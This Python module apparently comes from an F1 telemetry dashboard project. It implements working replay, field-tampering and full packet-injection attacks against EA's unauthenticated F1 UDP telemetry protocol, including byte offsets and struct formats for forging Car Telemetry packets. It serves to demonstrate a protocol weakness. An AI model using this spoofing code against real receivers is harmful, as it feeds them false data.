"""Telemetry spoofing / injection attack demonstrations.

STATUS: field_modification_attack, replay_attack, and full_injection_attack
are all implemented.

Demonstrates that EA's F1 UDP telemetry protocol has no authentication,
encryption, or integrity checking: any process that knows the target
host/port can send telemetry a receiving application -- such as this
project's own dashboard.py -- will accept and display as if it came from
the game.
"""

from __future__ import annotations

import socket
import struct
import time

from src.core.parser import _CAR_TELEMETRY_SIZE, _HEADER_SIZE, parse_packet_header
from src.core.telemetry_types import TelemetryData

# Byte offset of m_drs within one car's 60-byte CarTelemetryData block.
# See _CAR_TELEMETRY_FORMAT in parser.py: speed(2) + throttle/steer/brake(12)
# + clutch(1) + gear(1) + engineRPM(2) = 18 bytes in, then m_drs (1 byte).
_DRS_OFFSET_IN_BLOCK = 18

# Field name -> (offset within car block, size in bytes)
_SUPPORTED_FIELDS = {
    "drs": (_DRS_OFFSET_IN_BLOCK, 1),
}

# Struct formats for building packets from scratch (mirrors parser.py's
# _HEADER_FORMAT / _CAR_TELEMETRY_FORMAT -- kept local here so this module
# doesn't depend on parser.py's private constants for packet construction).
_HEADER_FORMAT = "<HBBBBBQfIIBB"
_CAR_TELEMETRY_FORMAT = "<HfffBbHBBH4H4B4BH4f4B"
_MAX_CARS = 22


def replay_attack(
    captured_packets: list[bytes], target_host: str, target_port: int
) -> None:
    """Resend previously captured raw UDP packets, unmodified, to a target.

    Demonstrates that packets carry no session/timestamp validation a
    receiver enforces -- a captured packet replayed later is
    indistinguishable from a live one.
    """
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    for packet in captured_packets:
        sock.sendto(packet, (target_host, target_port))
        time.sleep(0.1)  # light pacing, avoid bursting all at once


def field_modification_attack(
    base_packet: bytes, field_name: str, new_value: object
) -> bytes:
    """Take one real captured packet and tamper with a single field.

    Returns the crafted bytes; sending them is the caller's responsibility.
    Currently supports only field_name="drs" (new_value: bool/0/1).
    """
    if field_name not in _SUPPORTED_FIELDS:
        raise NotImplementedError(f"Field '{field_name}' not yet supported")

    header = parse_packet_header(base_packet)
    player_index = header["player_car_index"]

    offset_in_block, size = _SUPPORTED_FIELDS[field_name]
    absolute_offset = _HEADER_SIZE + (player_index * _CAR_TELEMETRY_SIZE) + offset_in_block

    if len(base_packet) < absolute_offset + size:
        raise ValueError("base_packet too short to contain the target field")

    tampered = bytearray(base_packet)

    if field_name == "drs":
        tampered[absolute_offset] = 1 if new_value else 0

    return bytes(tampered)


def full_injection_attack(
    target_host: str, target_port: int, fake_data: TelemetryData
) -> None:
    """Build and send an entirely synthetic packet from a TelemetryData
    object -- no real captured packet involved.

    Proves an attacker doesn't need to observe real traffic first to
    craft convincing telemetry: only knowledge of the publicly documented
    packet format (EA's own UDP specification) is required.
    """
    player_index = 0

    header = struct.pack(
        _HEADER_FORMAT,
        2024,               # packet_format
        25,                 # game_year
        1,                  # game_major_version
        0,                  # game_minor_version
        1,                  # packet_version
        6,                  # packet_id -- 6 = Car Telemetry
        999999999,          # session_uid (arbitrary, made up)
        0.0,                # session_time
        1,                  # frame_identifier
        1,                  # overall_frame_identifier
        player_index,
        255,                # secondary_player_car_index
    )

    drs_value = 1 if fake_data.drs_status == "OPEN" else 0
    player_car = struct.pack(
        _CAR_TELEMETRY_FORMAT,
        int(fake_data.speed),           # m_speed
        fake_data.throttle / 100.0,     # m_throttle (0.0-1.0)
        0.0,                             # m_steer
        fake_data.brake / 100.0,        # m_brake (0.0-1.0)
        0,                               # m_clutch
        fake_data.gear,                  # m_gear
        fake_data.rpm,                   # m_engineRPM
        drs_value,                       # m_drs
        0,                                # m_revLightsPercent
        0,                                # m_revLightsBitValue
        0, 0, 0, 0,                      # m_brakesTemperature[4]
        int(fake_data.tyre_temp_rl), int(fake_data.tyre_temp_rr),
        int(fake_data.tyre_temp_fl), int(fake_data.tyre_temp_fr),
        0, 0, 0, 0,                      # m_tyresInnerTemperature[4]
        90,                               # m_engineTemperature
        23.0, 23.0, 23.0, 23.0,          # m_tyresPressure[4]
        0, 0, 0, 0,                      # m_surfaceType[4]
    )

    empty_car = struct.pack(
        _CAR_TELEMETRY_FORMAT,
        0, 0.0, 0.0, 0.0, 0, 0, 0, 0, 0, 0,
        0, 0, 0, 0,
        0, 0, 0, 0,
        0, 0, 0, 0,
        0,
        0.0, 0.0, 0.0, 0.0,
        0, 0, 0, 0,
    )

    packet = header
    for car_index in range(_MAX_CARS):
        packet += player_car if car_index == player_index else empty_car
    packet += struct.pack("<BBb", 255, 255, 0)  # mfd/suggestedGear trailer

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.sendto(packet, (target_host, target_port))